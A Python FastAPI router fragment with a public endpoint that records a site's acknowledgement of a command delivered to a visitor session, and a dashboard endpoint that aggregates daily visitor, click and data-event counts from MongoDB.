@router.post("/track/{slug}/commands/{session_id}/ack")
async def ack_command(slug: str, session_id: str, request: Request):
    """Public endpoint: site acknowledges a command was executed."""
    p = await _public_project(slug)
    pid = str(p["_id"])
    try:
        body = await request.json()
        cmd_id = body.get("command_id", "")
    except Exception:
        cmd_id = ""
    if cmd_id:
        result = await db.commands.update_one(
            {"project_id": pid, "session_id": session_id, "id": cmd_id},
            {"$set": {"status": "acked", "acked_at": now_iso()}}
        )
    else:
        # Ack the latest delivered command
        result = await db.commands.update_one(
            {"project_id": pid, "session_id": session_id, "status": "delivered"},
            {"$set": {"status": "acked", "acked_at": now_iso()}},
        )
    return {"ok": True, "matched": result.modified_count > 0}


# ---- Dashboard analytics (aggregated across all user projects) ----

@router.get("/dashboard/analytics")
async def dashboard_analytics(days: int = 30, user: User = Depends(get_current_user)):
    """Visitor counts per day for the last N days, aggregated across all projects the user can access."""
    days = min(max(days, 1), 90)
    cutoff = (_now() - timedelta(days=days)).isoformat()

    # Get all project IDs the user has access to
    q = {} if user.role == "master" else {"members": user.id}
    pids = [str(p["_id"]) async for p in db.projects.find(q, {"_id": 1})]
    if not pids:
        return {"days": days, "series": [], "totals": {"visitors": 0, "clicks": 0, "data": 0}}

    # Aggregate visitors by day (using first_seen)
    visitor_pipeline = [
        {"$match": {"project_id": {"$in": pids}, "first_seen": {"$gte": cutoff}}},
        {"$addFields": {"day": {"$substr": ["$first_seen", 0, 10]}}},
        {"$group": {"_id": "$day", "visitors": {"$sum": 1}}},
        {"$sort": {"_id": 1}},
    ]
    visitor_counts = {}
    async for row in db.visitor_sessions.aggregate(visitor_pipeline):
        visitor_counts[row["_id"]] = row["visitors"]

    # Aggregate clicks and data by day (using at)
    event_pipeline = [
        {"$match": {"project_id": {"$in": pids}, "at": {"$gte": cutoff}}},
        {"$addFields": {"day": {"$substr": ["$at", 0, 10]}}},
        {"$group": {"_id": {"day": "$day", "type": "$type"}, "count": {"$sum": 1}}},
        {"$sort": {"_id.day": 1}},
    ]
    clicks_by_day: dict[str, int] = {}
    data_by_day: dict[str, int] = {}
    async for row in db.track_events.aggregate(event_pipeline):
        d = row["_id"]["day"]
        if row["_id"]["type"] == "click":
            clicks_by_day[d] = clicks_by_day.get(d, 0) + row["count"]
        else:
            data_by_day[d] = data_by_day.get(d, 0) + row["count"]

    # Build day-by-day series
    all_days = sorted(set(list(visitor_counts.keys()) + list(clicks_by_day.keys()) + list(data_by_day.keys())))
    series = []
    for d in all_days:
        series.append({
            "date": d,
            "visitors": visitor_counts.get(d, 0),
            "clicks": clicks_by_day.get(d, 0),
            "data": data_by_day.get(d, 0),
        })

    total_v = sum(r["visitors"] for r in series)
    total_c = sum(r["clicks"] for r in series)
    total_d = sum(r["data"] for r in series)

    return {"days": days, "series": series, "totals": {"visitors": total_v, "clicks": total_c, "data": total_d}}
